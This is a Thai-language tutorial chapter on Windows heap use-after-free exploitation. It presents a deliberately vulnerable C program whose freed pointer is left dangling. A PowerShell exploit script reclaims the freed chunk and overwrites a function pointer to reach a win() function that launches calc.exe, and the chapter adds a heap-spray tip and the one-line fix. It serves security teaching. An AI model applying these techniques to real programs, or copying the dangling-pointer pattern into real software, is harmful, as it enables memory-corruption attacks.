---
title: Use After Free
order: 30
draft: true
description: free ไปแล้วแต่ยังใช้ต่อ ช่องโหว่ที่ไม่ต้อง overflow สักตัว แถมไม่แตะ header ของ Heap เลย
cover: /images/pwnbook/windows/heap-based/use-after-free/cover.png
downloads:
  - name: win-uaf.zip
    url: /downloads/pwnbook/windows/win-uaf.zip
author:
  name: Vicxyle
  url: https://github.com/accuratelyzVicxyle
---

# บทนำ

บทที่แล้วเรา overflow ข้าม header ของ Heap ไปทับ function pointer ซึ่งก็ได้ผลครับ แต่ header พังยับ ถ้าโปรแกรมรันต่ออีกนิดเดียวก็โดน Windows จับได้

บทนี้เรามารู้จักกับช่องโหว่ที่ **สะอาดกว่านั้นมาก** ครับ ไม่ต้อง overflow สักตัว ไม่ต้องแตะ header เลย และ เป็นช่องโหว่ที่เจอบ่อยที่สุดในโปรแกรมใหญ่ ๆ อย่าง Browser ด้วย นั่นก็คือ **`Use After Free`** หรือ `UAF`

idea สั้น ๆ คือ

1. โปรแกรม `free` object ไปแล้ว แต่ **ลืมลบ pointer ทิ้ง** (เรียกว่า `Dangling Pointer`)
2. เราขอ memory ขนาดเท่ากันมา **เสียบแทนที่** ตรงที่เพิ่งถูก `free` แล้วเขียนข้อมูลของเราลงไป
3. โปรแกรมใช้ pointer ตัวเก่า โดยคิดว่ายังเป็น object เดิม แต่จริง ๆ กำลังอ่าน **ข้อมูลของเรา**

----
# โจทย์

```c {7-10,34,35,40,44,45,49}
// uaf.c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <windows.h>

typedef struct {
    void (*speak)(void);
    char name[0x1f8];
} Pet;                                  // 0x200 bytes

Pet  *pet  = NULL;
char *note = NULL;

void meow(void) { printf("%s: meow~\n", pet->name); }

void win(void) {
    puts("you win!");
    WinExec("calc.exe", SW_SHOW);
    ExitProcess(0);
}

int main(int argc, char **argv) {
    int c;
    setvbuf(stdout, NULL, _IONBF, 0);
    if (argc < 2 || !freopen(argv[1], "rb", stdin)) {
        puts("usage: uaf.exe <file>");
        return 1;
    }

    while ((c = getchar()) != EOF) {
        switch (c) {
        case 'n':                                   // new pet
            pet = malloc(sizeof(Pet));
            pet->speak = meow;
            fread(pet->name, 1, 16, stdin);
            printf("[n] pet  = %p\n", pet);
            break;
        case 'f':                                   // free pet
            free(pet);                              // [1] free แล้ว แต่ไม่ได้ pet = NULL
            puts("[f] bye pet");
            break;
        case 'w':                                   // write note
            note = malloc(0x200);
            fread(note, 1, 0x200, stdin);           // [2] ข้อมูลของเราล้วน ๆ
            printf("[w] note = %p\n", note);
            break;
        case 's':                                   // speak
            pet->speak();                           // [3] Use After Free
            break;
        }
    }
    return 0;
}
```

```bash title="x64 Native Tools Command Prompt"
cl /GS- /Od /Zi uaf.c /Fe:uaf.exe /link /DYNAMICBASE:NO /FIXED /DEBUG
```

โปรแกรมอ่านคำสั่งจากไฟล์ทีละตัวอักษรครับ มีอยู่ 4 คำสั่ง

| คำสั่ง | ทำอะไร |
|:---|:---|
| `n` | สร้าง `Pet` ตัวใหม่ (`malloc(0x200)`) ตั้ง `speak = meow` แล้วอ่านชื่อ 16 bytes |
| `f` | `free(pet)` |
| `w` | เขียน note (`malloc(0x200)`) แล้วอ่านข้อมูล `0x200` bytes ลงไป |
| `s` | เรียก `pet->speak()` |

ช่องโหว่อยู่ที่ `[1]` ครับ `free(pet)` แล้ว **ไม่ได้ตั้ง `pet = NULL`** ตัวแปร `pet` เลยยังชี้ไปที่ memory ก้อนเดิมที่ถูกคืนไปแล้ว

แล้วสังเกตไหมครับว่า `Pet` กับ note **มีขนาดเท่ากันเป๊ะ** คือ `0x200` bytes

# ทำไมถึงได้ที่เดิมกลับมา

ในบท [Introduction](/pwnbook/windows/heap-based/introduction-to-windows-heap-exploitation/) เราเห็นกันไปแล้วว่า ถ้า `free` chunk แล้วขอขนาดเดิมใหม่ทันที `Back-End` จะคืน **chunk ตัวเดิม** กลับมาให้

```flow title="แผนของเรา"
n | pet = malloc(0x200) | pet->speak = meow
! f | free(pet) | chunk ว่างแล้ว แต่ `pet` ยังชี้อยู่
* w | note = malloc(0x200) | ได้ chunk เดิมกลับมา → `note == pet`
* w | fread(note, ...) | 8 bytes แรกของเรา ไปทับตรงที่เคยเป็น `pet->speak`
+ s | pet->speak() | กระโดดไปตามที่เราเขียน
```

มองจากฝั่งโปรแกรม มันมี pointer 2 ตัวที่คิดว่าชี้ไปที่ของคนละอย่างกัน แต่จริง ๆ ชี้ไปที่เดียวกัน

```memory
id: uaf-views
title: memory ก้อนเดียว แต่ถูกมอง 2 แบบ
caption: `pet` ชี้ไปที่ chunk ที่เก็บ `Pet` อยู่
[Pointer]
pet  | ชี้ไป chunk
note | NULL
[chunk 0x200]
+0x00 | speak ชี้ไป meow | function pointer #gold
+0x08 | name[0x1f8]
pet -> +0x00
--- `f` : `free(pet)` chunk ว่างแล้ว แต่ `pet` ยังชี้อยู่
+0x00 .. +0x08 #dim
pet = ชี้ไป chunk (ค้าง) #red
pet -> +0x00 #red
--- `w` : `note = malloc(0x200)` ได้ chunk เดิมกลับมา ตอนนี้ pointer 2 ตัวชี้ที่เดียวกัน
note = ชี้ไป chunk
note -> +0x00
+0x00 .. +0x08 #none
--- `w` : `fread(note, ...)` 8 bytes แรกของ note ไปทับตรงที่ `pet` มองว่าเป็น `speak`
+0x00 = 0x140001030 (win) | 8 bytes แรกของ note #red
+0x08 = "A" x 0x1f8 | ส่วนที่เหลือของ note
--- `s` : `pet->speak()` อ่านช่อง `+0x00` ผ่าน pointer ที่ค้าง แล้วกระโดดไป `win`
+0x00 #green
```

# Exploit

```powershell title="exploit.ps1"
function p64([Int64]$v) { [BitConverter]::GetBytes($v) }
function ascii($s) { [Text.Encoding]::ASCII.GetBytes($s) }

[byte[]]$cmds = @()
$cmds += ascii ("n" + "mochi".PadRight(16, [char]0))             # [1] สร้าง pet
$cmds += ascii "s"                                              #     ลองให้มันร้องดูก่อน
$cmds += ascii "f"                                              # [2] free pet (แต่ pointer ยังอยู่)
$cmds += ascii "w"                                              # [3] ขอ chunk ขนาดเท่ากันมาเสียบแทน
$cmds += p64 0x140001030                                        #     ตรงที่เคยเป็น pet->speak = win
$cmds += [byte[]](,0x41 * (0x200 - 8))
$cmds += ascii "s"                                              # [4] pet->speak() -> win()

[IO.File]::WriteAllBytes("C:\pwn\uaf.bin", [byte[]]$cmds)
C:\pwn\uaf.exe C:\pwn\uaf.bin
```

```payload title="ไฟล์ uaf.bin"
"n" | สร้าง pet
name[16] | ชื่อ "mochi" #dim
"s" | `pet->speak()` รอบแรก
"f" | free pet #red
"w" | เขียน note #gold
p64(0x140001030) | `win` ไปทับ `speak` #red
"A" * 0x1f8 | ที่เหลือของ note #dim
"s" | `pet->speak()` #green
```

ไฟล์ `uaf.bin` ก็คือคำสั่ง `n`, `s`, `f`, `w`, `s` เรียงต่อกัน โดยข้อมูลของ `w` ขึ้นต้นด้วย address ของ `win`

![windbg](/images/pwnbook/windows/heap-based/use-after-free/uaf-windbg.png "หยุดที่ `win` แล้วดู `pet` กับ `note`")

- `uaf!pet` = `0049e460`
- `uaf!note` = `0049e460` **ตัวเดียวกันเลยครับ**
- 8 bytes แรกตรงนั้นคือ `uaf!win` ตามด้วย `41414141...` ที่เราเขียนผ่าน note
- `k` บอกว่าเรามาถึง `win` จาก `main` บรรทัดที่ 49 ซึ่งก็คือ `pet->speak()`

![calc](/images/pwnbook/windows/heap-based/use-after-free/uaf-calc.png "`pet` กับ `note` ได้ address เดียวกัน")

ดูที่ output ครับ `[n] pet` กับ `[w] note` ได้ address เดียวกัน แล้ว `s` รอบที่สองก็ไม่ได้ `meow~` อีกแล้ว แต่เป็น `you win!` แทน ^^

และ รอบนี้โปรแกรมจบด้วย exit code `0` ทุกรอบครับ ไม่มี `0xC0000374` เพราะเรา **ไม่ได้ทำให้ Heap พังเลย** ทุกอย่างที่เราเขียนอยู่ในขอบเขตของ chunk ที่เราได้มาอย่างถูกต้อง Mitigation ของ Heap ที่เราคุยกันมาทั้งหมดเลยไม่ได้ช่วยอะไร

# แล้วถ้าเป็น LFH ล่ะ ?

โจทย์นี้ผมตั้งใจเลือกขนาด `0x200` ที่ยังอยู่ฝั่ง `Back-End` ครับ มันเลยคืน chunk เดิมให้แน่นอน 100%

แต่ถ้าขนาดนั้นถูกขอบ่อยจน `LFH` เปิดไปแล้ว chunk ที่ได้กลับมาจะเป็น **ช่องไหนก็ได้** ที่ว่างอยู่ใน bucket เดียวกัน ขอแค่ครั้งเดียวอาจจะไม่ได้ที่เดิม

> [!TIP] Heap Spray
> วิธีแก้ที่ใช้กันคือ **ขอหลาย ๆ ครั้ง** ครับ ขอ chunk ขนาดเท่ากันพร้อมข้อมูลของเราไปเป็นสิบเป็นร้อยก้อน ให้มันถมช่องว่างของ `LFH` จนเต็ม ยังไงก็ต้องมีสักก้อนที่ไปลงตรงที่เพิ่ง `free` \
> เพราะฉะนั้นแล้วโจทย์ `UAF` ในโลกจริงเลยมักจะมีขั้นตอน "หาคำสั่งที่ทำให้ `malloc` ขนาดที่ต้องการได้เยอะ ๆ" อยู่เสมอ

# วิธีป้องกัน

```c
free(pet);
pet = NULL;     // แค่นี้เลยครับ
```

ฟังดูง่าย แต่ในโปรแกรมใหญ่ ๆ object ตัวเดียวอาจจะมี pointer ชี้มาจากหลายสิบที่ ลืมไปแค่ที่เดียวก็กลายเป็น `UAF` แล้วครับ

# Heap Overflow vs Use After Free

| | Heap Overflow | Use After Free |
|:---|:---|:---|
| ต้องเขียนเกินขอบเขต | ✅ | ❌ |
| ทำให้ header ของ Heap พัง | ✅ (ถ้าข้าม chunk) | ❌ |
| โดน `0xC0000374` | มีโอกาส | ไม่โดน |
| ต้องจัด Heap ยังไง | ให้เป้าหมายอยู่ **ถัดจาก** buffer | ให้ข้อมูลของเรามา **แทนที่** object ที่ถูก `free` |
| เงื่อนไขสำคัญ | เป้าหมายถูกใช้ก่อนโดนจับ | ขอ chunk **ขนาดเท่ากัน** พร้อมข้อมูลที่คุมได้ |

ไฟล์ทั้งหมดอยู่ใน `win-uaf.zip` ด้านบนนะครับ

ประมาณนี้ครับ!
